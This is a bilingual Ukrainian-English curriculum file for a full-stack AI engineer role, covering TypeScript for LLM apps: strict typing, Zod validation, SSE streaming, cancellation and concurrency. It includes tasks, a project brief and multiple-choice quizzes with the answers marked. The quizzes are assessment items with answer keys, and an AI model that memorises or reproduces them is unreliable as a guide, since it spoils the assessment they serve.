# Full-stack AI Engineer

uk: Full-stack AI Engineer
en: Full-stack AI Engineer
order: 15

## Summary

uk: Доводить LLM-фічі до користувача повним стеком: TypeScript і Next.js на фронтенді, streaming-відповіді, tool calling і generative UI через AI SDK, звʼязка з Python-бекендом. Відповідає за те, щоб AI-фіча працювала в браузері швидко, передбачувано і з чесним інтерфейсом, а не лише як API.
en: Ships LLM features to users across the full stack: TypeScript and Next.js on the frontend, streaming answers, tool calling and generative UI with the AI SDK, and the link to a Python backend. Owns making an AI feature work in the browser fast, predictably and with an honest interface, not only as an API.

## Targets

| Skill | Middle | Senior |
| --- | --- | --- |
| python | 2 | 3 |
| testing | 2 | 3 |
| backend-api | 2 | 3 |
| api-design | 3 | 4 |
| docker-ci | 2 | 3 |
| llm-basics | 2 | 3 |
| llm-apis | 3 | 4 |
| structured-output | 2 | 3 |
| tool-calling | 2 | 3 |
| llm-cost-latency | 1 | 2 |
| rag-pipelines | 1 | 2 |
| eval-design | 2 | 3 |
| ai-ux | 2 | 3 |
| typescript | 3 | 4 |
| nextjs | 3 | 4 |
| ai-sdk-ui | 3 | 4 |
| fullstack-ai-integration | 2 | 4 |
| prompt-injection | 1 | 2 |
| llm-observability | 1 | 2 |
| ai-system-design | 2 | 3 |
| algorithms | 2 | 3 |
| interview-prep | 3 | 4 |

## Skill: typescript

uk: TypeScript для AI-застосунків
en: TypeScript for AI applications

### Description

uk: TypeScript на рівні продакшн-коду для розробника, що прийшов з Python: structural typing, union types і narrowing, discriminated unions, generics і utility types, `unknown` замість `any`, strict `tsconfig`. Runtime-частина: ES modules, `async`/`await` і Promises, event loop у Node.js, `fetch`, `AbortController` і Web Streams для streaming-відповідей. Оскільки типи зникають після компіляції, дані ззовні (відповіді API, JSON від моделі) перевіряються в runtime через Zod. Інструменти: pnpm, ESLint, Vitest. На TypeScript написані фронтенди й багато AI SDK (Vercel AI SDK, офіційні SDK Anthropic і OpenAI, MCP SDK).
en: Production-level TypeScript for a developer coming from Python: structural typing, union types and narrowing, discriminated unions, generics and utility types, `unknown` instead of `any`, a strict `tsconfig`. The runtime side: ES modules, `async`/`await` and Promises, the Node.js event loop, `fetch`, `AbortController` and Web Streams for streaming responses. Since types disappear after compilation, outside data (API responses, JSON from a model) is checked at runtime with Zod. Tooling: pnpm, ESLint, Vitest. Frontends and many AI SDKs (the Vercel AI SDK, the official Anthropic and OpenAI SDKs, the MCP SDK) are written in TypeScript.

### Sources

- [TypeScript Handbook](https://www.typescriptlang.org/docs/handbook/intro.html)
- [TypeScript: TSConfig Reference](https://www.typescriptlang.org/tsconfig/)
- [Zod documentation](https://zod.dev/)
- [Node.js: Learn](https://nodejs.org/en/learn)
- [MDN: Using promises](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Using_promises)
- [MDN: Streams API](https://developer.mozilla.org/en-US/docs/Web/API/Streams_API)
- [Vitest documentation](https://vitest.dev/guide/)

### Tasks

- uk: Створити проєкт через pnpm з `tsconfig`, де ввімкнено `strict` і `noUncheckedIndexedAccess`, ES modules і скрипти для `tsc --noEmit`, ESLint і Vitest.
  en: Create a project with pnpm with a `tsconfig` that enables `strict` and `noUncheckedIndexedAccess`, ES modules, and scripts for `tsc --noEmit`, ESLint and Vitest.
- uk: Описати події streaming-відповіді моделі як discriminated union (`text-delta`, `tool-call`, `error`, `finish`) і написати обробник зі `switch`, де гілка `default` перевіряє `never`, тож новий тип події без обробки дає помилку компіляції.
  en: Model the events of a streaming model response as a discriminated union (`text-delta`, `tool-call`, `error`, `finish`) and write a handler with a `switch` whose `default` branch checks `never`, so a new event type without handling fails to compile.
- uk: Описати схемою Zod відповідь `GET https://api.github.com/repos/{owner}/{repo}` (5-6 полів), вивести тип через `z.infer`, перевіряти відповідь `fetch` через `safeParse` у runtime і покрити Vitest-тестами 3 невалідні payloads (пропущене поле, неправильний тип, `null`).
  en: Describe the response of `GET https://api.github.com/repos/{owner}/{repo}` (5-6 fields) with a Zod schema, derive the type with `z.infer`, validate the `fetch` response at runtime with `safeParse`, and cover 3 invalid payloads (missing field, wrong type, `null`) with Vitest tests.
- uk: Викликати TypeScript SDK Anthropic або OpenAI (потрібен платний API-ключ, центи) зі streaming довгої відповіді, друкувати текст по мірі надходження та скасовувати запит через `AbortController` через 2 секунди, друкуючи `aborted` і кількість отриманих символів.
  en: Call the Anthropic or OpenAI TypeScript SDK (needs a paid API key, a few cents) streaming a long answer, print text as it arrives, and cancel the request with an `AbortController` after 2 seconds, printing `aborted` and the number of characters received.
- uk: Написати мінімальний FastAPI-endpoint, що стрімить 20 SSE-подій `data: {"i": n}`, і прочитати його через `fetch`, `ReadableStream` і `TextDecoder`; Vitest-тест подає потік, розрізаний посередині події й посередині UTF-8 символу, і перевіряє, що розібрано рівно 20 подій.
  en: Write a minimal FastAPI endpoint that streams 20 SSE events `data: {"i": n}` and read it with `fetch`, `ReadableStream` and `TextDecoder`. A Vitest test feeds a stream split mid-event and mid-UTF-8-character and checks that exactly 20 events are parsed.
- uk: Виконати 20 запитів до моделі з обмеженням у 3 паралельні, retry з exponential backoff на 429 і `Promise.allSettled`, перевіривши поведінку тестами Vitest з замоканим `fetch`.
  en: Run 20 model requests with at most 3 in parallel, retry with exponential backoff on 429 and `Promise.allSettled`, and check the behaviour with Vitest tests over a mocked `fetch`.

### Project

uk: Типізований TypeScript-клієнт для LLM Q&A-бекенду з `POST /v1/ask` (JSON-відповідь з цитатами) і `POST /v1/ask/stream` (SSE-події `text-delta`, `citation`, `error`, `finish`), описаного OpenAPI-схемою FastAPI `openapi/openapi.json` (FastAPI-застосунок з Task 5, розширений цими двома endpoints, або зразок схеми зі scaffold): (1) типи згенеровані зі схеми через `openapi-typescript`, а відповіді додатково перевіряються Zod у runtime; (2) streaming-відповіді через SSE віддаються як async iterator зі скасуванням через `AbortSignal`; (3) timeout на запит і retry з exponential backoff на 429 і 5xx з урахуванням `Retry-After`, помилки описані як discriminated union; (4) пакет зі strict `tsconfig`, ESLint і Vitest у CI, а CI падає, якщо згенеровані типи розійшлися зі схемою.
en: A typed TypeScript client for an LLM Q&A backend with `POST /v1/ask` (a JSON answer with citations) and `POST /v1/ask/stream` (SSE events `text-delta`, `citation`, `error`, `finish`), described by the FastAPI OpenAPI schema `openapi/openapi.json` (the Task 5 FastAPI app extended with these two endpoints, or the sample schema in the scaffold): (1) types are generated from the schema with `openapi-typescript`, and responses are also validated with Zod at runtime; (2) streaming answers over SSE are exposed as an async iterator with cancellation through an `AbortSignal`; (3) a per-request timeout and retry with exponential backoff on 429 and 5xx that honours `Retry-After`, with errors modelled as a discriminated union; (4) a package with a strict `tsconfig`, ESLint and Vitest in CI, and CI fails when the generated types drift from the schema.

### Quiz: basic

#### 1

uk: Відповідь моделі описана типом `Answer`, і код робить `JSON.parse(text) as Answer`. Чому цього недостатньо?
en: A model response is described by an `Answer` type, and the code does `JSON.parse(text) as Answer`. Why is this not enough?

- [ ] uk: `as` повільніший за звичайне присвоєння й гальмує обробку відповіді
  en: `as` is slower than a plain assignment and slows down response handling
- [x] uk: Типи зникають після компіляції, тож `as` нічого не перевіряє в runtime
  en: Types disappear after compilation, so `as` checks nothing at runtime
- [ ] uk: `JSON.parse` не підтримує вкладені обʼєкти без явного reviver
  en: `JSON.parse` does not support nested objects without an explicit reviver
- [ ] uk: `as` працює лише з класами, а не з типами чи interfaces
  en: `as` only works with classes, not with types or interfaces

why.uk: Type assertion лише каже компілятору повірити на слово. Якщо модель поверне інше поле чи інший тип, помилка вилізе пізніше й далеко від джерела. Схема Zod перевіряє дані в момент отримання.
why.en: A type assertion only tells the compiler to take your word for it. If the model returns a different field or type, the error surfaces later and far from its source. A Zod schema checks the data the moment it arrives.

#### 2

uk: Чим `unknown` відрізняється від `any`?
en: How does `unknown` differ from `any`?

- [x] uk: Значення `unknown` не можна використати, доки тип не звужено перевіркою
  en: An `unknown` value cannot be used until its type is narrowed by a check
- [ ] uk: `unknown` дозволений лише в параметрах функцій, а `any` — будь-де
  en: `unknown` is allowed only in function parameters, while `any` is allowed anywhere
- [ ] uk: `unknown` перевіряється в runtime, а `any` лише під час компіляції
  en: `unknown` is checked at runtime, while `any` is checked only at compile time
- [ ] uk: Різниці немає, це синоніми для зворотної сумісності
  en: There is no difference; they are synonyms kept for backward compatibility

why.uk: `any` вимикає перевірку типів для значення й усього, що з нього випливає. `unknown` змушує спершу перевірити тип (`typeof`, `in`, схема), тому підходить для даних ззовні.
why.en: `any` turns off type checking for the value and everything derived from it. `unknown` forces you to check the type first (`typeof`, `in`, a schema), which makes it the right type for outside data.

#### 3

uk: Події стриму описані discriminated union, а в `default` гілці `switch` стоїть `const _exhaustive: never = event`. Що це дає?
en: Stream events are a discriminated union, and the `default` branch of a `switch` has `const _exhaustive: never = event`. What does this give you?

- [ ] uk: Невідомі події ігноруються в runtime без помилки
  en: Unknown events are ignored at runtime without an error
- [ ] uk: `switch` виконується швидше, бо компілятор його оптимізує
  en: The `switch` runs faster because the compiler optimises it
- [x] uk: Новий тип події без своєї гілки дає помилку компіляції
  en: A new event type without its own branch fails to compile
- [ ] uk: Можна не вказувати поле `type` у кожній події
  en: You can omit the `type` field on every event

why.uk: Коли всі варіанти оброблено, у `default` тип звужується до `never`. Якщо в union додати новий варіант, присвоєння `never` ламається, і компілятор показує місце, яке треба доповнити.
why.en: When every variant is handled, the type in `default` narrows to `never`. Adding a new variant to the union breaks the `never` assignment, and the compiler points at the place to update.

#### 4

uk: Треба отримати відповіді моделі на 10 незалежних питань. Код робить `for (const q of questions) results.push(await ask(q))`. Що не так?
en: You need model answers to 10 independent questions. The code does `for (const q of questions) results.push(await ask(q))`. What is wrong?

- [ ] uk: `await` у циклі заборонений і дає помилку компіляції
  en: `await` inside a loop is forbidden and fails to compile
- [ ] uk: Результати прийдуть у випадковому порядку
  en: The results will arrive in random order
- [ ] uk: Запити підуть паралельно й перевищать rate limit
  en: The requests will run in parallel and exceed the rate limit
- [x] uk: Запити йдуть послідовно, і час складається з усіх
  en: The requests run one after another, so their times add up

why.uk: Кожен `await` чекає завершення попереднього запиту. Для незалежних запитів краще запускати їх разом через `Promise.all` або `Promise.allSettled`, обмеживши паралельність під rate limit провайдера.
why.en: Each `await` waits for the previous request to finish. Independent requests are better started together with `Promise.all` or `Promise.allSettled`, with concurrency capped to the provider's rate limit.

#### 5

uk: Функція приймає `{ role: string; content: string }`. Їй передають обʼєкт класу `ChatMessage`, який не оголошує `implements`, але має ці поля. Що буде?
en: A function takes `{ role: string; content: string }`. It is given an instance of a `ChatMessage` class that does not declare `implements` but has these fields. What happens?

- [x] uk: Код компілюється, бо TypeScript порівнює форму обʼєкта, а не назву типу
  en: The code compiles, because TypeScript compares the object's shape, not the type name
- [ ] uk: Помилка компіляції, бо без `implements` клас не вважається сумісним із цим типом
  en: A compile error, because without `implements` the class is not treated as compatible with the type
- [ ] uk: Код компілюється, але в runtime виникне `TypeError`
  en: The code compiles, but a `TypeError` is thrown at runtime
- [ ] uk: Помилка компіляції, бо класи не можна передавати замість object types
  en: A compile error, because classes cannot be passed in place of object types

why.uk: TypeScript використовує structural typing, як `Protocol` у Python: сумісність визначається наявними полями й їхніми типами.
why.en: TypeScript uses structural typing, like `Protocol` in Python: compatibility is decided by the fields present and their types.

#### 6

uk: Навіщо під час читання streaming-відповіді викликати `decoder.decode(chunk, { stream: true })`?
en: Why call `decoder.decode(chunk, { stream: true })` when reading a streaming response?

- [ ] uk: Щоб браузер стиснув дані перед передачею
  en: So the browser compresses the data before sending it
- [ ] uk: Щоб декодер автоматично розбивав потік тексту на окремі SSE-події
  en: So the decoder automatically splits the text stream into separate SSE events
- [x] uk: Бо багатобайтовий символ UTF-8 може бути розрізаний між chunks
  en: Because a multi-byte UTF-8 character can be split across chunks
- [ ] uk: Бо без цього `fetch` не повертає `response.body`
  en: Because without it `fetch` does not return `response.body`

why.uk: Межі chunks не збігаються з межами символів. З `stream: true` декодер тримає незавершені байти до наступного chunk, інакше кирилиця чи emoji перетворюються на `�`. Межі SSE-подій теж треба збирати окремо в буфері.
why.en: Chunk boundaries do not match character boundaries. With `stream: true` the decoder keeps incomplete bytes until the next chunk; otherwise Cyrillic or emoji turn into `�`. SSE event boundaries also have to be reassembled separately in a buffer.

#### 7

uk: Є функція `function isToolCall(p: Part): p is ToolCallPart { return p.type === 'tool-call' }`. Що дає тип повернення `p is ToolCallPart`?
en: There is a function `function isToolCall(p: Part): p is ToolCallPart { return p.type === 'tool-call' }`. What does the `p is ToolCallPart` return type give you?

- [ ] uk: TypeScript сам перевіряє в runtime, що `p` має всі поля `ToolCallPart`
  en: TypeScript itself checks at runtime that `p` has every field of `ToolCallPart`
- [ ] uk: Функція стає generic і приймає будь-який тип замість `Part`
  en: The function becomes generic and accepts any type instead of `Part`
- [x] uk: Після `if (isToolCall(p))` компілятор звужує тип `p` до `ToolCallPart`
  en: After `if (isToolCall(p))` the compiler narrows `p` to `ToolCallPart`
- [ ] uk: Це лише коментар для IDE, на перевірку типів він не впливає
  en: It is only a hint for the IDE and does not affect type checking

why.uk: Type predicate каже компілятору, як звужувати тип у гілці `if`. Але тіло функції пише людина: якщо перевірка неповна, компілятор повірить їй на слово.
why.en: A type predicate tells the compiler how to narrow the type inside the `if` branch. The function body is still written by hand: if the check is incomplete, the compiler takes it on trust.

#### 8

uk: Конфіг моделей оголошено як `const models = { fast: 'claude-haiku', smart: 'claude-opus' } satisfies Record<string, string>`. Чим це краще за анотацію `const models: Record<string, string> = ...`?
en: A model config is declared as `const models = { fast: 'claude-haiku', smart: 'claude-opus' } satisfies Record<string, string>`. How is this better than the annotation `const models: Record<string, string> = ...`?

- [ ] uk: `satisfies` перевіряє значення в runtime, а анотація лише під час компіляції
  en: `satisfies` checks the value at runtime, while the annotation checks only at compile time
- [x] uk: Тип перевіряється, але виведений тип зберігає точні ключі `fast` і `smart`
  en: The type is checked, but the inferred type keeps the exact keys `fast` and `smart`
- [ ] uk: `satisfies` робить обʼєкт незмінним, як `Object.freeze`, і блокує запис у runtime
  en: `satisfies` makes the object immutable, like `Object.freeze`, and blocks writes at runtime
- [ ] uk: Різниці немає, `satisfies` — новіший синтаксис того самого
  en: There is no difference; `satisfies` is newer syntax for the same thing

why.uk: З анотацією тип змінної стає `Record<string, string>`, і `models.fsat` компілюється. З `satisfies` перевірка є, а виведений тип лишається вузьким, тож одрук у ключі дасть помилку.
why.en: With the annotation the variable's type becomes `Record<string, string>`, and `models.fsat` compiles. With `satisfies` the check still happens, but the inferred type stays narrow, so a typo in a key is an error.

#### 9

uk: Схема відповіді моделі описана в Zod як `AnswerSchema`, а поруч вручну написано `interface Answer` з тими самими полями. Що краще?
en: The model response schema is described in Zod as `AnswerSchema`, and next to it an `interface Answer` with the same fields is written by hand. What is better?

- [ ] uk: Лишити обидва, бо Zod-схема не може бути джерелом TypeScript-типу
  en: Keep both, because a Zod schema cannot be the source of a TypeScript type
- [ ] uk: Прибрати схему й перевіряти дані через `instanceof Answer`
  en: Remove the schema and check the data with `instanceof Answer`
- [ ] uk: Генерувати Zod-схему з `interface` під час виконання програми
  en: Generate the Zod schema from the `interface` while the program runs
- [x] uk: Виводити тип через `type Answer = z.infer<typeof AnswerSchema>`
  en: Derive the type with `type Answer = z.infer<typeof AnswerSchema>`

why.uk: Тоді є одне джерело правди: змінили схему, і тип змінився разом з нею. `instanceof` не працює з interfaces, бо їх немає в runtime.
why.en: Then there is a single source of truth: change the schema and the type changes with it. `instanceof` does not work with interfaces, since they do not exist at runtime.

#### 10

uk: Тип `Message` має поля `id`, `createdAt`, `role` і `content`. Функція створення приймає все, крім `id` і `createdAt`, які додає база. Як це описати без дублювання полів?
en: The `Message` type has the fields `id`, `createdAt`, `role` and `content`. The create function takes everything except `id` and `createdAt`, which the database adds. How do you express this without duplicating fields?

- [x] `Omit<Message, 'id' | 'createdAt'>`
- [ ] uk: `Partial<Message>`, бо всі поля стануть необовʼязковими
  en: `Partial<Message>`, because all fields become optional
- [ ] uk: `Readonly<Message>`, бо `id` і `createdAt` не можна змінювати
  en: `Readonly<Message>`, because `id` and `createdAt` must not change
- [ ] uk: `Required<Message>` з подальшим видаленням полів у runtime
  en: `Required<Message>` and then deleting the fields at runtime

why.uk: `Omit` будує новий тип без указаних ключів і стежить за змінами `Message`. `Partial` зробив би необовʼязковими й `role` та `content`, тож порожній обʼєкт пройшов би перевірку.
why.en: `Omit` builds a new type without the given keys and follows changes to `Message`. `Partial` would also make `role` and `content` optional, so an empty object would pass.

#### 11

uk: З увімкненим `strict` код `const last = messages.find(m => m.role === 'user'); console.log(last.content)` не компілюється. Чому?
en: With `strict` enabled, the code `const last = messages.find(m => m.role === 'user'); console.log(last.content)` does not compile. Why?

- [ ] uk: `find` у strict-режимі повертає `unknown`, і результат треба привести через `as Message`
  en: In strict mode `find` returns `unknown`, and the result must be cast with `as Message`
- [ ] uk: Стрілкові функції в `find` заборонені без явного типу параметра `m: Message`
  en: Arrow functions in `find` are not allowed without an explicit parameter type `m: Message`
- [x] uk: `find` повертає `Message | undefined`, а strict вимагає обробити `undefined`
  en: `find` returns `Message | undefined`, and strict mode requires handling `undefined`
- [ ] uk: `console.log` приймає лише рядки, а `content` може бути іншого типу, ніж `string`
  en: `console.log` only takes strings, and `content` may be of a type other than `string`

why.uk: Без `strictNullChecks` такий код компілюється й падає в runtime з `TypeError`, коли елемента немає. Strict-режим змушує явно обробити цей випадок.
why.en: Without `strictNullChecks` this code compiles and fails at runtime with a `TypeError` when no element matches. Strict mode forces you to handle that case explicitly.

#### 12

uk: Користувач передав `temperature: 0`, а код робить `const t = options.temperature || 0.7`. Яке значення отримає `t`?
en: A user passes `temperature: 0`, and the code does `const t = options.temperature || 0.7`. What value does `t` get?

- [ ] uk: `0`, бо значення задане явно
  en: `0`, because the value is set explicitly
- [x] uk: `0.7`, бо `||` замінює й `0`; потрібен `??`
  en: `0.7`, because `||` also replaces `0`; use `??`
- [ ] uk: `undefined`, бо `0` не проходить перевірку типу
  en: `undefined`, because `0` fails the type check
- [ ] uk: Помилку компіляції через змішування `number` і `boolean`
  en: A compile error from mixing `number` and `boolean`

why.uk: `||` повертає праву частину для будь-якого falsy-значення: `0`, `''`, `false`. `??` спрацьовує лише на `null` і `undefined`, тож нуль збережеться.
why.en: `||` returns the right side for any falsy value: `0`, `''`, `false`. `??` only kicks in for `null` and `undefined`, so zero is kept.

#### 13

uk: Запит до моделі запущено як `fetch(url, { signal: controller.signal })`, і користувач натиснув «Стоп», що викликає `controller.abort()`. Що станеться з promise від `fetch`?
en: A model request was started as `fetch(url, { signal: controller.signal })`, and the user pressed "Stop", which calls `controller.abort()`. What happens to the promise from `fetch`?

- [ ] uk: Він тихо завершиться з `undefined`, тож обробляти в коді нічого не треба
  en: It quietly resolves with `undefined`, so there is nothing to handle
- [ ] uk: Він продовжить чекати, доки сервер сам не закриє зʼєднання після генерації
  en: It keeps waiting until the server closes the connection itself after generating
- [ ] uk: Він завершиться успішно з частиною відповіді, отриманою до скасування
  en: It resolves successfully with the part of the response received before the abort
- [x] uk: Він відхилиться з `AbortError`, який варто відрізняти від справжньої помилки
  en: It rejects with an `AbortError`, which you should tell apart from a real failure

why.uk: Скасування — це rejection з `DOMException` на імʼя `AbortError`. Якщо його не відфільтрувати, UI покаже користувачу «помилку» на його ж натискання «Стоп».
why.en: An abort is a rejection with a `DOMException` named `AbortError`. If you do not filter it out, the UI shows the user an "error" for their own press of "Stop".

#### 14

uk: Проєкт перевели на ES modules (`"type": "module"` у `package.json`), і рядок `path.join(__dirname, 'prompts')` падає з `ReferenceError`. Чому?
en: A project was moved to ES modules (`"type": "module"` in `package.json`), and the line `path.join(__dirname, 'prompts')` fails with a `ReferenceError`. Why?

- [ ] uk: У ES modules `__dirname` перейменовано на `__moduleDir` для сумісності з браузером
  en: In ES modules `__dirname` was renamed to `__moduleDir` for browser compatibility
- [x] uk: `__dirname` є лише в CommonJS; в ESM шлях беруть з `import.meta`
  en: `__dirname` exists only in CommonJS; ESM gets the path from `import.meta`
- [ ] uk: `path.join` в ESM працює лише з обʼєктами URL, а не зі звичайними рядками
  en: In ESM `path.join` works only with URL objects, not with plain strings
- [ ] uk: ES modules заборонено читати файли з диска без прапорця `--allow-fs-read`
  en: ES modules may not read files from disk without the `--allow-fs-read` flag

why.uk: `__dirname`, `__filename` і `require` — змінні обгортки CommonJS. В ESM їх немає, а шлях отримують через `import.meta.dirname` або `fileURLToPath(import.meta.url)`.
why.en: `__dirname`, `__filename` and `require` are variables of the CommonJS wrapper. ESM does not have them, and the path comes from `import.meta.dirname` or `fileURLToPath(import.meta.url)`.

#### 15

uk: Треба отримати summary для 20 документів, і невдача одного не має скасовувати решту: потрібні всі успішні результати й список невдалих. Що використати?
en: You need summaries for 20 documents, and a failure of one must not cancel the rest: you need all successful results and a list of the failed ones. What do you use?

- [ ] uk: `Promise.all` з `try/catch` навколо нього й логуванням помилки
  en: `Promise.all` wrapped in `try/catch` that logs the error
- [ ] uk: `Promise.race`, бо він чекає на всі promises і збирає їхні результати
  en: `Promise.race`, because it waits for every promise and collects the results
- [x] uk: `Promise.allSettled` і розбір статусів кожного результату
  en: `Promise.allSettled` and checking the status of each result
- [ ] uk: `Promise.any`, бо він повертає всі успішні результати
  en: `Promise.any`, because it returns every successful result

why.uk: `allSettled` чекає на всі promises і повертає статус кожного. `Promise.all` у `try/catch` дасть лише першу помилку й жодного результату, а `Promise.any` поверне тільки перший успішний.
why.en: `allSettled` waits for every promise and returns the status of each. `Promise.all` in a `try/catch` gives only the first error and no results, and `Promise.any` returns only the first success.

### Quiz: advanced

#### 1

uk: Код запускає 50 запитів до моделі через `Promise.all`, і один з них падає з помилкою. Що відбувається з рештою?
en: Code starts 50 model requests with `Promise.all`, and one of them fails. What happens to the rest?

- [ ] uk: Решта запитів автоматично скасовується через спільний abort signal, і токени більше не витрачаються
  en: The remaining requests are cancelled automatically through a shared abort signal, so no more tokens are spent
- [ ] uk: `Promise.all` чекає на всі запити й повертає масив з помилкою на місці невдалого
  en: `Promise.all` waits for every request and returns an array with the error in place of the failed one
- [x] uk: `Promise.all` одразу відхиляється, а решта запитів продовжує виконуватися й витрачати токени
  en: `Promise.all` rejects at once, while the other requests keep running and spending tokens
- [ ] uk: Невдалий запит автоматично повторюється, доки не завершиться успіхом
  en: The failed request is retried automatically until it succeeds

why.uk: Promise не скасовується сам по собі: `Promise.all` лише перестає чекати. Щоб зупинити решту, потрібен спільний `AbortController`; щоб зберегти успішні результати — `Promise.allSettled`, а обмеження паралельності захищає від rate limit.
why.en: A promise does not cancel itself: `Promise.all` only stops waiting. Stopping the rest needs a shared `AbortController`; keeping the successful results needs `Promise.allSettled`, and a concurrency cap protects against rate limits.

#### 2

uk: У Node.js-сервері route handler синхронно парсить 50-сторінковий PDF перед запитом до моделі. Під навантаженням усі запити, навіть прості, стають повільними. Чому і що робити?
en: In a Node.js server a route handler parses a 50-page PDF synchronously before calling the model. Under load every request, even simple ones, gets slow. Why, and what do you do?

- [x] uk: CPU-робота блокує event loop; винести парсинг у `worker_threads` або окремий сервіс
  en: CPU work blocks the event loop; move parsing to `worker_threads` or a separate service
- [ ] uk: Бракує памʼяті; збільшити `--max-old-space-size` і перезапустити сервер
  en: Memory is short; raise `--max-old-space-size` and restart the server
- [ ] uk: Модель відповідає повільно; ввімкнути streaming для всіх відповідей
  en: The model answers slowly; turn on streaming for every response
- [ ] uk: `await` у handler зайвий; прибрати його, щоб запити не чекали один на одного
  en: The `await` in the handler is unnecessary; remove it so requests stop waiting on each other

why.uk: Node.js виконує JavaScript в одному потоці. Поки синхронний парсинг займає CPU, event loop не обробляє інші запити. Асинхронні I/O-виклики до моделі не блокують, а важкі обчислення — блокують.
why.en: Node.js runs JavaScript on a single thread. While synchronous parsing holds the CPU, the event loop handles no other requests. Asynchronous I/O calls to the model do not block, but heavy computation does.

#### 3

uk: Бекенд на FastAPI, фронтенд на TypeScript. Типи запитів і відповідей вручну продубльовані з обох боків і регулярно розходяться. Який підхід найнадійніший?
en: The backend is FastAPI and the frontend is TypeScript. Request and response types are duplicated by hand on both sides and keep drifting apart. Which approach is most reliable?

- [ ] uk: Описати типи лише на фронтенді й видалити Pydantic-моделі з бекенду
  en: Define the types only on the frontend and remove the Pydantic models from the backend
- [ ] uk: Використовувати `any` для всіх відповідей API, щоб розбіжності не ламали збірку
  en: Use `any` for every API response so drift does not break the build
- [ ] uk: Перед кожним релізом вручну звіряти типи фронтенду й бекенду за спільним чеклистом команди
  en: Before every release, compare the frontend and backend types by hand against a shared team checklist
- [x] uk: Генерувати TypeScript-типи з OpenAPI-схеми бекенду і перевіряти в CI, що вони актуальні
  en: Generate the TypeScript types from the backend OpenAPI schema and check in CI that they are current

why.uk: Pydantic-моделі вже є єдиним джерелом правди, а FastAPI публікує з них OpenAPI-схему. Генерація типів (наприклад, `openapi-typescript`) і перевірка в CI перетворюють розбіжність на помилку збірки, а не на баг у production.
why.en: The Pydantic models are already the single source of truth, and FastAPI publishes an OpenAPI schema from them. Generating the types (for example, with `openapi-typescript`) and checking them in CI turns drift into a build error instead of a production bug.

#### 4

uk: Клієнт читає SSE-потік, ділить кожен chunk по `\n\n` і парсить кожну частину як JSON (після зрізання префікса `data: `). Зрідка трапляється `SyntaxError`. Яка причина?
en: A client reads an SSE stream, splits each chunk on `\n\n` and parses each part as JSON (after stripping the `data: ` prefix). Occasionally it throws a `SyntaxError`. What is the cause?

- [ ] uk: Сервер іноді надсилає подію без поля `data:`
  en: The server sometimes sends an event without a `data:` field
- [x] uk: Межі chunks не збігаються з межами подій, і неповна подія парситься раніше часу
  en: Chunk boundaries do not match event boundaries, so an incomplete event is parsed too early
- [ ] uk: `JSON.parse` не розбирає кирилицю й emoji без параметра `reviver`, тож такі події падають
  en: `JSON.parse` cannot parse Cyrillic or emoji without a `reviver` argument, so such events fail
- [ ] uk: Браузер обмежує розмір однієї SSE-події до 1 KB
  en: The browser limits a single SSE event to 1 KB

why.uk: Мережа ділить потік довільно, тож одна подія може прийти у двох chunks. Треба накопичувати текст у буфері, обробляти лише завершені події до `\n\n`, а хвіст лишати до наступного chunk.
why.en: The network splits the stream arbitrarily, so one event can arrive in two chunks. Accumulate the text in a buffer, handle only complete events up to `\n\n`, and keep the tail for the next chunk.

#### 5

uk: Функція `async function ask() { try { return callModel() } catch (e) { return fallback() } }`. Коли `callModel()` відхиляється, fallback не викликається. Чому?
en: A function `async function ask() { try { return callModel() } catch (e) { return fallback() } }`. When `callModel()` rejects, the fallback is not called. Why?

- [ ] uk: `catch` в async-функціях ловить лише синхронні помилки й ніколи не ловить rejections
  en: `catch` in async functions only catches synchronous errors and never catches rejections
- [x] uk: Promise повертається без `await`, тож rejection стається вже поза `try`
  en: The promise is returned without `await`, so the rejection happens outside the `try`
- [ ] uk: `fallback()` теж async, і її результат губиться без `await`
  en: `fallback()` is async too, and its result is lost without `await`
- [ ] uk: TypeScript прибирає `try/catch` під час компіляції в ES2017
  en: TypeScript strips the `try/catch` when compiling to ES2017

why.uk: `return callModel()` віддає promise назовні, і функція виходить з `try` раніше, ніж він відхилиться. `return await callModel()` чекає результат усередині `try`, тож `catch` спрацює.
why.en: `return callModel()` hands the promise out, and the function leaves the `try` before it rejects. `return await callModel()` waits for the result inside the `try`, so the `catch` runs.

#### 6

uk: `userId` і `conversationId` обидва мають тип `string`, і в коді їх двічі переплутали місцями у виклику `getConversation(userId, conversationId)`. Компілятор мовчав. Як захиститися на рівні типів?
en: `userId` and `conversationId` both have the type `string`, and twice the code swapped them in a call to `getConversation(userId, conversationId)`. The compiler said nothing. How do you guard against this at the type level?

- [ ] uk: Оголосити `type UserId = string`, бо кожен type alias створює окремий несумісний тип
  en: Declare `type UserId = string`, because every type alias creates a distinct incompatible type
- [ ] uk: Увімкнути `noImplicitAny`, і компілятор сам знайде переплутані аргументи однакового типу
  en: Enable `noImplicitAny`, and the compiler will find swapped arguments of the same type
- [x] uk: Branded type: `string & { readonly __brand: 'UserId' }`, що створюється після перевірки
  en: A branded type: `string & { readonly __brand: 'UserId' }`, created after validation
- [ ] uk: Замінити рядки на `number`, бо числові параметри TypeScript порівнює за позицією
  en: Replace the strings with `number`, because TypeScript compares numeric parameters by position

why.uk: Через structural typing alias лише дає нове імʼя, і два рядки сумісні. Brand додає фіктивне поле, тож `UserId` і `ConversationId` стають несумісними, а в runtime це звичайний рядок.
why.en: Because of structural typing an alias only adds a name, and two strings stay compatible. A brand adds a phantom field, so `UserId` and `ConversationId` become incompatible, while at runtime it is a plain string.

#### 7

uk: Аргументи tool від моделі перевіряються схемою `z.object({ query: z.string(), filters: FiltersSchema.optional() })`. Модель іноді пише `filter` замість `filters`: перевірка проходить, а фільтри тихо губляться. Що змінити?
en: Tool arguments from the model are checked with the schema `z.object({ query: z.string(), filters: FiltersSchema.optional() })`. The model sometimes writes `filter` instead of `filters`: validation passes, and the filters are silently lost. What do you change?

- [ ] uk: Перейти з `safeParse` на `parse`, бо `safeParse` не перевіряє optional-поля
  en: Switch from `safeParse` to `parse`, because `safeParse` skips optional fields
- [ ] uk: Взяти `z.looseObject`, щоб зберегти невідомі ключі й читати `filter` як запасний варіант
  en: Use `z.looseObject` to keep unknown keys and read `filter` as a fallback
- [x] uk: `z.object` мовчки відкидає невідомі ключі; `z.strictObject` зробить одрук помилкою
  en: `z.object` silently strips unknown keys; `z.strictObject` makes the typo an error
- [ ] uk: Задати `filters` як `z.any()`, щоб Zod приймав будь-яку назву цього поля
  en: Declare `filters` as `z.any()` so Zod accepts any name for this field

